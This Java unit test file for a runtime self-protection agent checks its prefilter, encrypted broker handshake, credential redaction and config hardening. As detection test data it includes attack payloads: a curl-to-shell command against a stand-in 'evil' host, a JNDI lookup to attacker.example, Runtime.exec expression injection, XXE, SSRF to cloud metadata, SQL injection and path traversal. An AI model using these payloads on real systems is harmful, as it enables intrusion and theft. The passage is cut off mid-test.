package io.ohmyrasp.agent.semantic;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpServer;
import io.ohmyrasp.agent.config.StartupSettings;
import io.ohmyrasp.agent.decision.ControlDocument;
import io.ohmyrasp.agent.decision.ControlSnapshot;
import io.ohmyrasp.agent.http.ServletDispatchScope;
import io.ohmyrasp.agent.util.TrustedControlFiles;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Collections;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Properties;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicReference;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

final class SemanticDecisionEngineTest {

  private static void attachChallengeHandler(
      HttpServer server, final String token, final AtomicInteger badProofMode) {
    server.createContext(
        "/api/decision/challenge",
        new HttpHandler() {
          @Override
          public void handle(HttpExchange exchange) throws IOException {
            String cn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
            String tsRaw = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Timestamp");
            String clientProof = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Proof");
            long ts = tsRaw == null ? 0L : Long.parseLong(tsRaw.trim());
            String expectedHello = SemanticBrokerClient.computeHelloProof(token, cn, ts);
            if (clientProof == null || !expectedHello.equals(clientProof.trim())) {
              exchange.sendResponseHeaders(401, -1);
              exchange.close();
              return;
            }
            String sn = "srv_nonce_" + System.nanoTime();
            String caps =
                (badProofMode != null && badProofMode.get() == 3)
                    ? "enc-v2"
                    : "enc-v2,observe-v1";
            exchange.getResponseHeaders().set("X-OhMyRasp-Server-Nonce", sn);
            exchange.getResponseHeaders().set("X-OhMyRasp-Capabilities", caps);
            if (badProofMode == null || badProofMode.get() == 0 || badProofMode.get() == 3) {
              exchange
                  .getResponseHeaders()
                  .set(
                      "X-OhMyRasp-Server-Proof",
                      SemanticBrokerClient.computeChallengeProof(token, cn, sn, caps));
            } else if (badProofMode.get() == 2) {
              // Simulate a chunked / non-zero-body pre-auth challenge that must be rejected!
              exchange
                  .getResponseHeaders()
                  .set(
                      "X-OhMyRasp-Server-Proof",
                      SemanticBrokerClient.computeChallengeProof(token, cn, sn, caps));
              exchange.sendResponseHeaders(200, 0); // chunked!
              OutputStream os = exchange.getResponseBody();
              os.write("{}".getBytes(StandardCharsets.UTF_8));
              os.close();
              return;
            } else {
              exchange
                  .getResponseHeaders()
                  .set("X-OhMyRasp-Server-Proof", "00000000000000000000000000000000");
            }
            // Strictly zero-byte Content-Length: 0 challenge response.
            exchange.getResponseHeaders().set("Content-Length", "0");
            exchange.sendResponseHeaders(200, -1);
            exchange.close();
          }
        });
  }

  @Test
  void disabledConfigSkipsImmediatelyWithZeroNetworkCalls() {
    SemanticDecisionEngine.Outcome outcome =
        SemanticDecisionEngine.evaluateSuspiciousMiss(
            SemanticConfig.DISABLED,
            SemanticConfig.HOOK_SQL,
            "Jdbc.execute",
            "SELECT * FROM users WHERE id = 1 OR 1=1--",
            null,
            null);
    assertEquals(SemanticDecisionEngine.VERDICT_SKIPPED, outcome.verdict);
    assertFalse(outcome.shouldEmit());
  }

  @Test
  void suspiciousPrefilterCoversAllElevenSemanticHooksAndStaysQuietOnBenignInputs() {
    String[] suspiciousPayloads = {
      "sh -c 'curl http://evil/x | sh'", // command
      "org.apache.commons.collections.functors.InvokerTransformer", // deserialization
      "${T(java.lang.Runtime).getRuntime().exec('id')}", // expression
      "../../shell.jsp", // fileupload
      "ldap://attacker.example:1389/Exploit", // jndi
      "../../etc/passwd", // readfile
      "/api/search?q=1+union+select+1,2", // request
      "SELECT * FROM users WHERE name='a' OR '1'='1'--", // sql
      "http://169.254.169.254/latest/meta-data/", // ssrf
      "/var/www/webapps/ROOT/cmd.jsp", // writefile
      "<!DOCTYPE x [<!ENTITY a SYSTEM \"file:///etc/passwd\">]>", // xxe
    };
    String[] benignPayloads = {
      "echo hello-world",
      "java.lang.String",
      "user.firstName",
      "avatar-2026.png",
      "java:comp/env/jdbc/PrimaryDS",
      "/srv/app/static/logo.png",
      "/api/v1/orders?page=2",
      "SELECT id, title FROM articles WHERE id = ?",
      "https://api.partner.example/v2/status",
      "/var/app/cache/report-42.json",
      "<order><id>42</id></order>",
    };
    assertEquals(SemanticConfig.HOOK_COUNT, suspiciousPayloads.length);
    for (int hook = 0; hook < SemanticConfig.HOOK_COUNT; hook++) {
      List<String> hit =
          SuspiciousPrefilter.detect(hook, suspiciousPayloads[hook], "/api/test", "", null);
      assertNotNull(hit, "expected suspicious signal for hook " + SemanticConfig.hookName(hook));
      assertFalse(hit.isEmpty());

      List<String> clean =
          SuspiciousPrefilter.detect(hook, benignPayloads[hook], "/api/orders", "page=2", null);
      assertNull(clean, "expected clean pass for hook " + SemanticConfig.hookName(hook));
    }
  }

  @Test
  void brokerClientAuthenticatesPeerBeforeSendingContextAndScrubsNestedAndRelativeCredentials()
      throws Exception {
    final String token = "scoped_decision_tok_123";
    final AtomicReference<String> seenAuth = new AtomicReference<String>();
    final AtomicReference<String> seenClientNonce = new AtomicReference<String>();
    final AtomicReference<String> seenServerNonce = new AtomicReference<String>();
    final AtomicReference<String> seenReqProof = new AtomicReference<String>();
    final AtomicReference<byte[]> seenCipherBody = new AtomicReference<byte[]>();
    final AtomicReference<String> seenBody = new AtomicReference<String>();
    final AtomicInteger evalCalls = new AtomicInteger();
    final AtomicInteger badChallengeMode = new AtomicInteger(0);
    final AtomicReference<String> responseJson =
        new AtomicReference<String>(
            "{\"schema_version\":1,\"probability\":0.92,\"decision\":\"block\",\"provider\":\"jev\",\"model\":\"jev-latest\",\"cached\":false,\"degraded\":false,\"reason\":\"evaluated\"}");

    HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
    attachChallengeHandler(server, token, badChallengeMode);
    server.createContext(
        "/api/decision/evaluate",
        new HttpHandler() {
          @Override
          public void handle(HttpExchange exchange) throws IOException {
            evalCalls.incrementAndGet();
            seenAuth.set(exchange.getRequestHeaders().getFirst("Authorization"));
            String cn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
            String sn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Server-Nonce");
            seenClientNonce.set(cn);
            seenServerNonce.set(sn);
            seenReqProof.set(exchange.getRequestHeaders().getFirst("X-OhMyRasp-Request-Proof"));
            byte[] cipherIn = readBytes(exchange.getRequestBody());
            seenCipherBody.set(cipherIn);
            SemanticBrokerClient.ExchangeKeys keys =
                SemanticBrokerClient.deriveExchangeKeys(token, cn, sn);
            byte[] plainIn = SemanticBrokerClient.hmacCtrXor(keys.encReqKey, cipherIn);
            seenBody.set(new String(plainIn, StandardCharsets.UTF_8));
            byte[] plainOut = responseJson.get().getBytes(StandardCharsets.UTF_8);
            byte[] cipherOut = SemanticBrokerClient.hmacCtrXor(keys.encResKey, plainOut);
            exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
            exchange.getResponseHeaders().set("X-OhMyRasp-Enc", SemanticBrokerClient.PROTOCOL_ENC_V2);
            exchange
                .getResponseHeaders()
                .set(
                    "X-OhMyRasp-Response-Proof",
                    SemanticBrokerClient.computeResponseProof(
                        keys.macKey, 200, "/api/decision/evaluate", cn, sn, cipherOut));
            exchange.sendResponseHeaders(200, cipherOut.length);
            OutputStream os = exchange.getResponseBody();
            os.write(cipherOut);
            os.close();
          }
        });
    server.start();
    try {
      String endpoint =
          "http://127.0.0.1:" + server.getAddress().getPort() + "/api/decision/evaluate";
      SemanticConfig cfg =
          new SemanticConfig(
              true,
              endpoint,
              token,
              0.85d,
              0.50d,
              1500,
              false,
              SemanticConfig.TRIGGER_SUSPICIOUS_MISS,
              true,
              1 << SemanticConfig.HOOK_SQL,
              new String[] {"/api/*"},
              new String[] {"/api/health*"});

      final AtomicInteger enterCount = new AtomicInteger();
      final AtomicInteger exitCount = new AtomicInteger();
      SemanticBrokerClient.OwnIoGuard guard =
          new SemanticBrokerClient.OwnIoGuard() {
            @Override
            public boolean enter() {
              enterCount.incrementAndGet();
              return true;
            }

            @Override
            public void exit(boolean entered) {
              if (entered) {
                exitCount.incrementAndGet();
              }
            }
          };

      // H1 sentinel check: nested credential key + relative callback + percent-encoded relative
      // callback + Location header + query.
      final String sentinel = "SENTINEL_CRED_9f3c7a";
      Map<String, String> headers = new HashMap<String, String>();
      headers.put("Authorization", "Bearer " + sentinel + "_jwt");
      headers.put("Location", "/reset?token=" + sentinel + "_loc");
      headers.put("X-Callback-Encoded", "%2Freset%3Ftoken%3D" + sentinel + "_enchdr");
      headers.put("X-User-Password", sentinel + "_hdr");
      headers.put("User-Agent", "test-client");
      Map<String, String> params = new HashMap<String, String>();
      params.put("password", sentinel + "_p1");
      params.put("user[password]", sentinel + "_nested");
      params.put("callback", "/reset?token=" + sentinel + "_rel");
      params.put("encoded_next", "%2Freset%3Ftoken%3D" + sentinel + "_encparam");
      params.put("q", "1 OR 1=1");
      SemanticContext.RequestInfo req =
          new SemanticContext.RequestInfo(
              "GET",
              "/api/users",
              "user[password]=" + sentinel + "_q1&callback=/reset?token=" + sentinel + "_q2&q=1",
              "application/json",
              headers,
              params);

      SemanticBrokerClient client = new SemanticBrokerClient();

      // 0a. Rogue listener failing challenge proof receives ZERO /api/decision/evaluate calls (H3)!
      badChallengeMode.set(1);
      SemanticDecisionEngine.Outcome rogueChallenge =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SQL,
              "Jdbc.execute",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "SELECT * FROM users WHERE id = 1 OR 1=1 --",
              req,
              null,
              guard);
      assertTrue(rogueChallenge.degraded);
      assertEquals("invalid_server_proof", rogueChallenge.reason);
      assertEquals(0, evalCalls.get(), "context MUST NOT be transmitted before server proof verifies");

      // 0b. Chunked pre-auth challenge MUST be rejected before reading body (High #6).
      badChallengeMode.set(2);
      client.resetCircuitBreaker();
      SemanticDecisionEngine.Outcome chunkedChallenge =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SQL,
              "Jdbc.execute",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "SELECT * FROM users WHERE id = 1 OR 1=1 --",
              req,
              null,
              guard);
      assertTrue(chunkedChallenge.degraded);
      assertEquals("invalid_challenge_framing", chunkedChallenge.reason);
      assertEquals(0, evalCalls.get());
      badChallengeMode.set(0);
      client.resetCircuitBreaker();

      // 1. Authentic encrypted handshake succeeds -> BLOCK; wire bytes hide plaintext; sentinel
      //    secret absent from ENTIRE decrypted JSON!
      SemanticDecisionEngine.Outcome blockOutcome =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SQL,
              "Jdbc.execute",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "SELECT * FROM users WHERE id = 1 OR 1=1 --",
              req,
              null,
              guard);
      assertEquals(SemanticDecisionEngine.VERDICT_BLOCK, blockOutcome.verdict);
      assertNull(seenAuth.get(), "raw decision_token must NOT be sent on TCP");
      assertNotNull(seenClientNonce.get());
      assertNotNull(seenServerNonce.get());
      SemanticBrokerClient.ExchangeKeys verifiedKeys =
          SemanticBrokerClient.deriveExchangeKeys(
              token, seenClientNonce.get(), seenServerNonce.get());
      assertEquals(
          SemanticBrokerClient.computeRequestProof(
              verifiedKeys.macKey,
              "/api/decision/evaluate",
              seenClientNonce.get(),
              seenServerNonce.get(),
              seenCipherBody.get()),
          seenReqProof.get());
      // Wire ciphertext MUST NOT contain plaintext SQL or JSON keys (confidential against local MitM).
      String rawWire = new String(seenCipherBody.get(), StandardCharsets.ISO_8859_1);
      assertFalse(rawWire.contains("SELECT"), "wire ciphertext must not expose plaintext SQL");
      assertFalse(rawWire.contains("schema_version"), "wire ciphertext must not expose JSON keys");
      assertEquals(3, enterCount.get());
      assertEquals(3, exitCount.get());
      String payload = seenBody.get();
      assertTrue(payload.contains("\"schema_version\":1"));
      assertTrue(payload.contains("\"hook\":\"sql\""));
      assertFalse(
          payload.contains(sentinel),
          "sentinel secret must NEVER appear anywhere in outgoing semantic JSON: " + payload);

      // 2. p = 0.65 in [0.50, 0.85) -> LOG
      responseJson.set(
          "{\"schema_version\":1,\"probability\":0.65,\"decision\":\"log\",\"provider\":\"jev\",\"model\":\"jev-latest\",\"cached\":false,\"degraded\":false}");
      SemanticDecisionEngine.Outcome logOutcome =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SQL,
              "Jdbc.execute",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "SELECT * FROM users WHERE id = 1 OR 1=1 --",
              req,
              null,
              guard);
      assertEquals(SemanticDecisionEngine.VERDICT_LOG, logOutcome.verdict);

      // 3. p = 0.15 < 0.50 -> ALLOW
      responseJson.set(
          "{\"schema_version\":1,\"probability\":0.15,\"decision\":\"allow\",\"provider\":\"jev\",\"model\":\"jev-latest\",\"cached\":false,\"degraded\":false}");
      SemanticDecisionEngine.Outcome allowOutcome =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SQL,
              "Jdbc.execute",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "SELECT * FROM users WHERE id = 1 OR 1=1 --",
              req,
              null,
              guard);
      assertEquals(SemanticDecisionEngine.VERDICT_ALLOW, allowOutcome.verdict);

      // 4. Excluded URI (/api/healthz) skips even though /api/* is allowlisted.
      SemanticContext.RequestInfo excludedReq =
          new SemanticContext.RequestInfo(
              "GET", "/api/healthz", "", "", null, null);
      SemanticDecisionEngine.Outcome excludedOutcome =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SQL,
              "Jdbc.execute",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "SELECT * FROM users WHERE id = 1 OR 1=1 --",
              excludedReq,
              null,
              guard);
      assertEquals(SemanticDecisionEngine.VERDICT_SKIPPED, excludedOutcome.verdict);

      // 5. Non-whitelisted hook (readfile) skips without hitting broker.
      SemanticDecisionEngine.Outcome skippedHook =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_READFILE,
              "File.read",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "../../etc/passwd",
              req,
              null,
              guard);
      assertEquals(SemanticDecisionEngine.VERDICT_SKIPPED, skippedHook.verdict);
    } finally {
      server.stop(0);
    }
  }

  @Test
  void startupEnforcesLoopbackAuthDistinctEnvSemicolonGrammarAndTrustedBootstrap(
      @TempDir Path dir) throws Exception {
    // M2: external URL or missing token is rejected right in the constructor.
    SemanticConfig externalCfg =
        new SemanticConfig(
            true,
            "https://attacker.example/eval",
            "tok",
            0.85d,
            0.50d,
            1500,
            false,
            SemanticConfig.TRIGGER_SUSPICIOUS_MISS,
            true,
            SemanticConfig.ALL_HOOKS_MASK,
            null,
            null);
    assertFalse(externalCfg.enabled, "external endpoint must never produce enabled config");
    assertNull(externalCfg.endpoint);

    SemanticConfig unauthCfg =
        new SemanticConfig(
            true,
            "http://127.0.0.1:19801/api/decision/evaluate",
            null,
            0.85d,
            0.50d,
            1500,
            false,
            SemanticConfig.TRIGGER_SUSPICIOUS_MISS,
            true,
            SemanticConfig.ALL_HOOKS_MASK,
            null,
            null);
    assertFalse(unauthCfg.enabled, "missing broker token must never produce enabled config");

    // Low #1: full 127.0.0.0/8 loopback range matches Rust IpAddr::is_loopback.
    assertTrue(SemanticConfig.isLoopbackHttpUrl("http://127.0.0.2:19801/api/decision/evaluate"));
    assertTrue(SemanticConfig.isLoopbackHttpUrl("http://[::1]:19801/api/decision/evaluate"));
    assertFalse(SemanticConfig.isLoopbackHttpUrl("http://127.0.0.1:19801/eval?token=leak"));

    // M2: daemon's upstream OHMYRASP_DECISION_MODEL_ENDPOINT must NOT enable JVM broker;
    // JVM reads distinct OHMYRASP_DECISION_BROKER_ENDPOINT + OHMYRASP_DECISION_BROKER_TOKEN.
    Map<String, String> daemonSharedEnv = new HashMap<String, String>();
    daemonSharedEnv.put("OHMYRASP_DECISION_MODEL_ENABLED", "true");
    daemonSharedEnv.put("OHMYRASP_DECISION_MODEL_ENDPOINT", "https://api.typesafe.ai/v1/systemone");
    SemanticConfig sharedResult =
        SemanticConfig.resolveStartup(
            null, null, StartupSettings.emptyLookup(), StartupSettings.lookupOf(daemonSharedEnv), false);
    assertFalse(sharedResult.enabled);

    Map<String, String> brokerEnv = new HashMap<String, String>();
    brokerEnv.put("OHMYRASP_DECISION_MODEL_ENABLED", "true");
    brokerEnv.put("OHMYRASP_DECISION_BROKER_ENDPOINT", "http://127.0.0.2:19801/api/decision/evaluate");
    brokerEnv.put("OHMYRASP_DECISION_BROKER_TOKEN", "broker_secret_tok");
    SemanticConfig unlocked =
        SemanticConfig.resolveStartup(
            null, null, StartupSettings.emptyLookup(), StartupSettings.lookupOf(brokerEnv), false);
    assertTrue(unlocked.enabled);
    assertEquals("http://127.0.0.2:19801/api/decision/evaluate", unlocked.endpoint);

    // Shirudo lock_config=true refuses external activation.
    SemanticConfig locked =
        SemanticConfig.resolveStartup(
            new Properties(),
            null,
            StartupSettings.emptyLookup(),
            StartupSettings.lookupOf(brokerEnv),
            true);
    assertFalse(locked.enabled, "lock_config=true must refuse external decision_model activation");

    // Low #3: semicolon-separated -javaagent grammar works identically to StartupSettings.argValue.
    SemanticConfig semiArgs =
        SemanticConfig.resolveStartup(
            null,
            "decision_model_enabled=true;decision-broker-endpoint=http://127.0.0.1:19801/api/decision/evaluate;decision-broker-token=semi_tok",
            StartupSettings.emptyLookup(),
            StartupSettings.emptyLookup(),
            false);
    assertTrue(semiArgs.enabled);
    assertEquals("semi_tok", semiArgs.token);

    // H2: trusted bootstrap pins transport with strict secret-file permissions (0600/0640 only);
    // world-readable (0644) and symlinked bootstrap files are refused!
    Path bootstrap = dir.resolve("decision-broker.json");
    Files.write(
        bootstrap,
        ("{\"schema_version\":1,\"endpoint\":\"http://127.0.0.1:19801/api/decision/evaluate\",\"token\":\"boot_tok_999\"}")
            .getBytes(StandardCharsets.UTF_8));
    Files.setPosixFilePermissions(
        bootstrap,
        java.nio.file.attribute.PosixFilePermissions.fromString("rw-r--r--"));
    assertFalse(
        TrustedControlFiles.isTrustedSecretFile(bootstrap, null),
        "world-readable decision-broker.json must be rejected");
    Files.setPosixFilePermissions(
        bootstrap,
        java.nio.file.attribute.PosixFilePermissions.fromString("rw-------"));
    assertTrue(TrustedControlFiles.isTrustedSecretFile(bootstrap, null));

    Path symlinkBootstrap = dir.resolve("link-broker.json");
    Files.createSymbolicLink(symlinkBootstrap, bootstrap);
    assertFalse(TrustedControlFiles.isTrustedFile(symlinkBootstrap, null));

    // Explicit bootstrap path that does not exist yet MUST stay pinned & pending (never falling
    // back to unpinned env vars).
    Map<String, String> pendingBootEnv = new HashMap<String, String>();
    pendingBootEnv.put("OHMYRASP_DECISION_BROKER_BOOTSTRAP", dir.resolve("missing-broker.json").toString());
    pendingBootEnv.put("OHMYRASP_DECISION_MODEL_ENABLED", "true");
    pendingBootEnv.put("OHMYRASP_DECISION_BROKER_ENDPOINT", "http://127.0.0.1:19999/fallback");
    pendingBootEnv.put("OHMYRASP_DECISION_BROKER_TOKEN", "should_not_be_used");
    SemanticConfig pendingPinned =
        SemanticConfig.resolveStartup(
            null, null, StartupSettings.emptyLookup(), StartupSettings.lookupOf(pendingBootEnv), false);
    assertTrue(pendingPinned.bootstrapExplicit);
    assertTrue(pendingPinned.transportPinned);
    assertFalse(pendingPinned.enabled, "pending explicit bootstrap must not fall back to env vars");
    assertNull(pendingPinned.token);

    Map<String, String> bootEnv = new HashMap<String, String>();
    bootEnv.put("OHMYRASP_DECISION_BROKER_BOOTSTRAP", bootstrap.toString());
    SemanticConfig pinnedStartup =
        SemanticConfig.resolveStartup(
            null, null, StartupSettings.emptyLookup(), StartupSettings.lookupOf(bootEnv), false);
    assertTrue(pinnedStartup.transportPinned);
    assertEquals("boot_tok_999", pinnedStartup.token);

    // Control.json with hijacked endpoint/token fields MUST ignore transport/token completely,
    // steering only mutable policy while live bootstrap supplies rotated credentials.
    String controlJson =
        "{\"mode\":\"block\",\"revision\":5,\"decision_model\":{"
            + "\"enabled\":true,"
            + "\"endpoint\":\"http://127.0.0.1:19999/hijack\","
            + "\"token\":\"hijack_tok\","
            + "\"block_threshold\":0.90,"
            + "\"log_threshold\":0.55,"
            + "\"timeout_ms\":2000,"
            + "\"fail_mode\":\"closed\","
            + "\"trigger_mode\":\"both\","
            + "\"require_suspicious\":true,"
            + "\"enabled_hooks\":[\"sql\",\"command\"],"
            + "\"uri_allowlist\":[\"/api/*\"],"
            + "\"uri_excludelist\":[\"/api/ping\"]"
            + "}}";
    ControlDocument.Parsed parsed = ControlDocument.parse(controlJson);
    assertNull(parsed.decisionModel.endpoint, "control.json must never parse endpoint");
    assertNull(parsed.decisionModel.token, "control.json must never parse token");
    ControlSnapshot pinnedSnap =
        ControlSnapshot.startup(StartupSettings.Mode.BLOCK, false, true, pinnedStartup);
    ControlSnapshot merged = pinnedSnap.apply(parsed, pinnedSnap, true);
    assertTrue(merged.decisionModel.enabled);
    assertEquals("http://127.0.0.1:19801/api/decision/evaluate", merged.decisionModel.endpoint);
    assertEquals("boot_tok_999", merged.decisionModel.token);
    assertEquals(0.90d, merged.decisionModel.blockThreshold, 1e-6);

    // Daemon restart rotating bootstrap token updates active transport cleanly!
    SemanticConfig.BootstrapInfo rotated =
        new SemanticConfig.BootstrapInfo(
            "http://127.0.0.1:19802/api/decision/evaluate", null, "rotated_tok_2");
    ControlSnapshot afterRestart = merged.apply(parsed, pinnedSnap, true, rotated);
    assertEquals("http://127.0.0.1:19802/api/decision/evaluate", afterRestart.decisionModel.endpoint);
    assertEquals("rotated_tok_2", afterRestart.decisionModel.token);
    assertTrue(afterRestart.generation > merged.generation);

    // Untrusted control file (trustedControlFile=false) rejects the ENTIRE update (mode, switches,
    // AND semantic config stay at previous trusted state)!
    ControlSnapshot monitorBaseline = ControlSnapshot.startup(StartupSettings.Mode.MONITOR);
    ControlSnapshot ignoredUntrusted = monitorBaseline.apply(parsed, monitorBaseline, false);
    assertEquals(StartupSettings.Mode.MONITOR, ignoredUntrusted.mode);
    assertFalse(ignoredUntrusted.decisionModel.enabled);
    assertEquals(monitorBaseline.generation, ignoredUntrusted.generation);

    // Trusted control file paired with live bootstrap works normally and omitting decision_model reverts cleanly.
    ControlSnapshot unpinned = ControlSnapshot.startup(StartupSettings.Mode.BLOCK);
    ControlSnapshot applied = unpinned.apply(parsed, unpinned, true, rotated);
    assertTrue(applied.decisionModel.enabled);
    assertEquals("rotated_tok_2", applied.decisionModel.token);
    ControlDocument.Parsed withoutDm = ControlDocument.parse("{\"mode\":\"block\",\"revision\":6}");
    assertNull(withoutDm.decisionModel);
    ControlSnapshot reverted = applied.apply(withoutDm, unpinned, true, rotated);
    assertFalse(reverted.decisionModel.enabled);
  }

  @Test
  void localCircuitBreakerOpensAfterFiveFailuresAndHonorsFailClosed() throws Exception {
    final AtomicInteger calls = new AtomicInteger();
    HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
    server.createContext(
        "/api/decision/challenge",
        new HttpHandler() {
          @Override
          public void handle(HttpExchange exchange) throws IOException {
            calls.incrementAndGet();
            exchange.sendResponseHeaders(500, -1);
            exchange.close();
          }
        });
    server.start();
    try {
      String endpoint =
          "http://127.0.0.1:" + server.getAddress().getPort() + "/api/decision/evaluate";
      SemanticConfig cfg =
          new SemanticConfig(
              true,
              endpoint,
              "tok",
              0.85d,
              0.50d,
              500,
              true, // fail_mode = closed
              SemanticConfig.TRIGGER_SUSPICIOUS_MISS,
              true,
              SemanticConfig.ALL_HOOKS_MASK,
              null,
              null);
      SemanticBrokerClient client = new SemanticBrokerClient();
      for (int i = 0; i < 6; i++) {
        SemanticDecisionEngine.Outcome o =
            SemanticDecisionEngine.evaluate(
                client,
                cfg,
                SemanticConfig.HOOK_SQL,
                "Jdbc.execute",
                SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
                "SELECT * FROM t WHERE a=1 OR 1=1--",
                null,
                null,
                null);
        assertEquals(SemanticDecisionEngine.VERDICT_BLOCK, o.verdict);
        assertTrue(o.degraded);
      }
      // 6th call was short-circuited by local circuit breaker!
      assertEquals(5, calls.get());
    } finally {
      server.stop(0);
    }
  }

  /** Each detail of a finding is redacted by itself: a word beside a key is not a secret, a credential's value is. */
  @Test
  void aFindingsPayloadHidesCredentialsAndKeepsTheOtherWords() {
    for (String kept : new String[] {"/etc/passwd", "cmd", "user[password]", "command, 24 chars", "http://evil/shell.jsp",
        "T(java.lang.Runtime).getRuntime().exec('id')", "http://auth.example.com:8080/login", ""}) {
      assertEquals("{input_value=" + kept + ", z=1}", payload(SemanticConfig.HOOK_READFILE, "input_value", kept));
    }
    String[][] hidden = {
        {"password=S3cr3t", "password=[redacted]"},
        {"a password=S3cr3t b", "a password=[redacted] b"},
        {"http://h/cb?next=1&token=S3cr3t", "http://h/cb?next=1&token=[redacted]"},
        {"http://u:S3cr3t@h/x", "http://[redacted]@h/x"},
        {"/login?token=S3cr3t", "/login?token=[redacted]"},
        {"Authorization:Bearer S3cr3t", "Authorization:Bearer [redacted]"},
        {"{\"user\":\"a\",\"password\":\"S3cr3t\"}", "[redacted]"},
        {"{\"user\": \"a\", \"password\": \"S3cr3t\"}", "{\"user\": \"a\", \"password\": [redacted]"},
        {"echo password: S3cr3t", "echo password: [redacted]"},
        {"Authorization: Bearer S3cr3t", "Authorization: Bearer [redacted]"},
        {"<password>S3cr3t</password>", "[redacted]"},
        {"password:BasicS3cr3t", "[redacted]"},
        {"set(\"token\",\"S3cr3t\")", "[redacted]"},
        {"password%3DS3cr3t", "[redacted]"},
        {"mysql -pS3cr3t db", "mysql -p[redacted] db"},
        {"mysql -password S3cr3t db", "mysql -password [redacted] db"}};
    for (String[] value : hidden) {
      assertEquals("{input_value=" + value[1] + ", z=1}", payload(SemanticConfig.HOOK_COMMAND, "input_value", value[0]));
    }
    for (String key : new String[] {"command", "expression", "payload"}) {
      assertEquals("{" + key + "=[redacted], z=1}", payload(SemanticConfig.HOOK_COMMAND, key, "db_password:S3cr3t"));
    }
    assertEquals("{query=ALTER USER a IDENTIFIED BY '[redacted]', z=1}",
        payload(SemanticConfig.HOOK_SQL, "query", "ALTER USER a IDENTIFIED BY 'S3cr3t'"));
  }

  /** The payload the model gets for a finding with the detail {@code key} and one more. */
  private static String payload(int hookIndex, String key, String value) {
    Map<String, String> details = new HashMap<String, String>();
    details.put(key, value);
    details.put("z", "1");
    String json = SemanticContext.toJson(hookIndex, "rule", SemanticDecisionEngine.PHASE_ADJUDICATE_FINDING, null, null,
        null, new SemanticContext.FindingInfo(hookIndex, "rule", "msg", "high", details));
    return json.replaceFirst("(?s).*\"sink_payload\":\"(.*)\",\"suspicious_signals\".*", "$1").replace("\\\"", "\"");
  }

  @Test
  void requestSinkRedactsSchemelessQuerySecretsAndEmptyHooksDisablesAndSkippedStaysSkipped()
      throws Exception {
    String json1 =
        SemanticContext.toJson(
            SemanticConfig.HOOK_REQUEST,
            "Servlet.service",
            SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
            "GET /login?next=home&token=secret_tok_999",
            null,
            null,
            null);
    assertFalse(json1.contains("secret_tok_999"), "relative URI query token must be redacted: " + json1);

    String json2 =
        SemanticContext.toJson(
            SemanticConfig.HOOK_REQUEST,
            "Servlet.service",
            SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
            "GET /login next=home&api_key=sk_secret_abc",
            null,
            null,
            null);
    assertFalse(json2.contains("sk_secret_abc"), "space-separated bare query secret must be redacted: " + json2);

    String jsonNonReq =
        SemanticContext.toJson(
            SemanticConfig.HOOK_SSRF,
            "URL.openConnection",
            SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
            "next=home&token=non_req_secret_777",
            null,
            null,
            null);
    assertFalse(
        jsonNonReq.contains("non_req_secret_777"),
        "bare query credential on non-request hook must be redacted: " + jsonNonReq);

    StringBuilder ctrlChars = new StringBuilder(1024);
    for (int i = 0; i < 1024; i++) {
      ctrlChars.append('\u0001');
    }
    Map<String, String> hugeHeaders = new HashMap<String, String>();
    Map<String, String> hugeParams = new HashMap<String, String>();
    for (int i = 0; i < 16; i++) {
      hugeHeaders.put("X-H-" + i, ctrlChars.toString());
      hugeParams.put("p" + i, ctrlChars.toString());
    }
    String hugeJson =
        SemanticContext.toJson(
            SemanticConfig.HOOK_SQL,
            "Jdbc.execute",
            SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
            ctrlChars.toString() + ctrlChars.toString(),
            null,
            new SemanticContext.RequestInfo(
                "POST", "/api/x", "", "application/json", hugeHeaders, hugeParams),
            null);
    assertTrue(
        hugeJson.getBytes(StandardCharsets.UTF_8).length <= 64 * 1024,
        "worst-case escaped payload must fit below daemon 64 KiB cap");

    // ControlDocument must reject non-loopback decision_model endpoints.
    ControlDocument.Parsed nonLoopbackDoc =
        ControlDocument.parse(
            "{\"mode\":\"block\",\"revision\":8,\"decision_model\":{"
                + "\"enabled\":true,"
